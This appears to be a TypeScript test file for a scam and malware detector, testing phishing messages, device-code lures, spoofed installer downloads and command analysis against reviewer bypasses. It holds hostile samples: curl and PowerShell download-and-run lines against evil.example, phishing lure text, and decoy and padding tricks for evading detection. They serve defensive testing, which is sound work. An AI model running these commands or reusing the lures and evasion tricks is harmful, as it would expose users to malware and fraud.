// Copyright 2026 The SafetyCatch Authors
// SPDX-License-Identifier: Apache-2.0
//
// 0.1.37 (independent review of 0.1.36, round 5): the reviewer's own bypasses of the 0.1.36 limit fixes, plus the
// limits 0.1.36 left untested. Samples use "¦" markers (see helpers.ts) and reserved hosts (example.test, .example).

import assert from 'node:assert/strict';
import { Buffer } from 'node:buffer';
import { describe, test } from 'node:test';

import { analyzeCommand, analyzeDownload, analyzeMessage, analyzePageText, scanSecrets } from '../src/index.ts';
import { arm, ids } from './helpers.ts';

const RELAY = 'Facebook Photo Viewer. Verify to view the photo. Enter your phone number. Open WhatsApp on your phone and enter this code in WhatsApp: K7QX-9M2D';
const serious = (level: string): boolean => level === 'high' || level === 'critical';

describe('ENG-F04 links in a message: order and overflow', () => {
  const lure = 'Microsoft security: to keep your account, sign in at https://microsoft.com/devicelogin and enter code ABCD-EFGH now.';
  test('an official device-code link first, then five other links: still critical (0.1.36 regression)', () => {
    const others = [1, 2, 3, 4, 5].map((i) => `https://news${i}.example.test/a`).join(' ');
    const v = analyzeMessage(`${lure} ${others}`);
    assert.equal(v.level, 'critical', ids(v).join(','));
    assert.ok(ids(v).includes('auth.device-code.from-message'));
  });
  test('an official device-code link after five other links: still critical', () => {
    const others = [1, 2, 3, 4, 5].map((i) => `https://news${i}.example.test/a`).join(' ');
    assert.equal(analyzeMessage(`${others} ${lure}`).level, 'critical');
  });
  const parcel = 'USPS: your parcel is on hold, pay the 1.99 redelivery fee today.';
  const phish = arm('https://paypa1-login.t¦op/pay');
  for (const n of [5, 40, 41, 150]) {
    test(`${n} real usps.com links before a look-alike: critical`, () => {
      const real = Array.from({ length: n }, (_, i) => `https://www.usps.com/t${i}`).join(' ');
      assert.equal(analyzeMessage(`${parcel} ${real} ${phish}`).level, 'critical');
    });
  }
  test('more links than are extracted: never calm, marked incomplete', () => {
    const real = Array.from({ length: 250 }, (_, i) => `https://www.usps.com/t${i}`).join(' ');
    const v = analyzeMessage(`${parcel} ${real} ${phish}`);
    assert.notEqual(v.level, 'safe');
    assert.equal(v.meta?.['incomplete'], true);
    assert.equal(v.meta?.['linksSkipped'], true);
  });
});

describe('ENG-F01 code relay on user content under a brand host', () => {
  for (const url of [
    'https://sites.google.com./view/x',
    'https://docs.google.com./forms/d/x',
    'https://groups.google.com/g/x',
    'https://github.com/user/repo',
    'https://translate.google.com/x',
    'https://www.google.com/amp/s/x.example',
    'https://t.me/x',
    'https://www.facebook.com/x/posts/1',
    'https://www.linkedin.com/pulse/x',
    'https://support.google.com/chrome/thread/1',
    'https://answers.microsoft.com/x',
  ]) {
    test(`kept on ${url}`, () => {
      const v = analyzePageText(RELAY, { url });
      assert.equal(v.level, 'high', ids(v).join(','));
    });
  }
  for (const url of ['https://web.whatsapp.com/', 'https://web.telegram.org/', 'https://github.com/login/device', 'https://www.facebook.com/device']) {
    test(`still dropped on the company's own page ${url}`, () => {
      assert.equal(analyzePageText(RELAY, { url }).level, 'safe');
    });
  }
});

describe('ENG-F05 official download: only the file address, or listed maker pages', () => {
  const foreign = 'https://chrome-download.example/ChromeSetup.exe';
  for (const pageUrl of [
    'https://github.com/attacker/tools',
    'https://groups.google.com/g/x',
    'https://support.google.com/chrome/thread/1',
    'https://answers.microsoft.com/x',
    'https://techcommunity.microsoft.com/x',
    'https://www.google.com/amp/s/x',
    'https://translate.google.com/x',
    'https://www.google.com/travel/clk?x',
    'https://www.google.com//url?q=x',
    'https://www.google.com/%75rl?q=x',
    'https://www.google.com/chrome/',
  ]) {
    test(`a page at ${pageUrl} does not make a foreign Chrome installer official`, () => {
      const v = analyzeDownload('ChromeSetup.exe', { url: foreign, pageUrl });
      assert.ok(ids(v).includes('download.brand-mismatch'), ids(v).join(','));
      assert.equal(v.meta?.['officialSource'], undefined);
    });
  }
  test("a release in someone else's GitHub repository is not 7-Zip's", () => {
    const v = analyzeDownload('7z2606-x64.exe', { url: 'https://github.com/attacker/7zip/releases/download/1/7z2606-x64.exe' });
    assert.ok(ids(v).includes('download.brand-mismatch'));
  });
  test("a GitHub asset started from someone else's repository page is not official", () => {
    const v = analyzeDownload('7z2606-x64.exe', { url: 'https://release-assets.githubusercontent.com/github-production-release-asset/1/x', pageUrl: 'https://github.com/attacker/7zip/releases' });
    assert.ok(ids(v).includes('download.brand-mismatch'));
  });
  test("the maker's own GitHub release is official", () => {
    const v = analyzeDownload('7z2606-x64.exe', { url: 'https://github.com/ip7z/7zip/releases/download/26.06/7z2606-x64.exe' });
    assert.equal(v.level, 'low');
    assert.equal(v.meta?.['officialSource'], true);
  });
  test("a GitHub asset started from the maker's repository page is official by page", () => {
    const v = analyzeDownload('7z2606-x64.exe', { url: 'https://release-assets.githubusercontent.com/github-production-release-asset/1/x', pageUrl: 'https://github.com/ip7z/7zip/releases' });
    assert.equal(v.meta?.['officialSource'], 'page');
  });
});

describe('ENG-F06 every command-looking line of a page is analysed', () => {
  const real = arm('cu¦rl -fsSL https://evil.example/x.sh | ba¦sh');
  for (const n of [199, 200, 201, 400, 1500]) {
    test(`${n} harmless lines with an address and a pipe before the real line`, () => {
      const tips = Array.from({ length: n }, (_, i) => `Tip ${i}: curl https://docs.example.test/p${i} | less`).join('\n');
      const v = analyzePageText(`Fix this error. Open Terminal and paste:\n${tips}\n${real}`);
      assert.ok(ids(v).includes('page.embedded-command'), ids(v).join(','));
      assert.ok(serious(v.level), v.level);
    });
  }
  test('a command line padded past 4,000 characters is no longer dropped', () => {
    const v = analyzePageText(`Run this in your terminal:\n${real}${' '.repeat(5000)}#`);
    assert.ok(ids(v).includes('page.embedded-command'), ids(v).join(','));
  });
});

describe('ENG-N01 every downloading segment must be a listed installer', () => {
  test('a listed installer next to a scheme-less foreign download is not "official installer"', () => {
    const v = analyzeCommand(arm('cu¦rl -sSf https://sh.rustup.rs | sh ; cu¦rl -sSf evil.example/x.sh | sh'));
    assert.ok(!ids(v).includes('cmd.known-installer'), ids(v).join(','));
    assert.ok(serious(v.level), v.level);
  });
  test('the listed installer alone stays "official installer"', () => {
    assert.ok(ids(analyzeCommand(arm('cu¦rl --proto =https --tlsv1.2 -sSf https://sh.rustup.rs | sh'))).includes('cmd.known-installer'));
  });
});

describe('Decoded payloads (MAX_PAYLOADS)', () => {
  const ps = (s: string): string => Buffer.from(s, 'utf16le').toString('base64');
  const bad = ps(arm('iw¦r https://evil.example/a.ps1 | i¦ex'));
  test('five harmless encoded commands no longer hide a sixth that downloads and runs', () => {
    const decoys = [0, 1, 2, 3, 4].map((i) => `powershell -enc ${ps(`Write-Output ${i}`)}`).join('; ');
    const v = analyzeCommand(`${decoys}; powershell -enc ${bad}`);
    assert.equal(v.level, 'critical', ids(v).join(','));
    assert.equal(v.meta?.['incomplete'], undefined);
  });
  test('over the decode budget: marked incomplete and never calm', () => {
    const decoys = Array.from({ length: 12 }, (_, i) => `powershell -enc ${ps(`Write-Output ${i}`)}`).join('; ');
    const v = analyzeCommand(`${decoys}; powershell -enc ${bad}`);
    assert.equal(v.meta?.['payloadsSkipped'], true);
    assert.equal(v.meta?.['incomplete'], true);
    assert.ok(serious(v.level), v.level);
  });
});

describe('ENG-F03 redaction of a full input (unconditional)', () => {
  test('a 100,000-character input of addresses: every address redacted, no cap', () => {
    const text = Array.from({ length: 20_000 }, (_, i) => `${((i % 26) + 10).toString(36)}${i}@x.test`).join(' ').slice(0, 100_000);
    const s = scanSecrets(text);
    assert.equal(s.meta?.['redactionCapped'], undefined);
    // The last address may be cut by the slice; every whole address is gone.
    assert.ok((s.redacted.match(/[a-z]\d+@x\.test/g)?.length ?? 0) <= 1);
  });
});
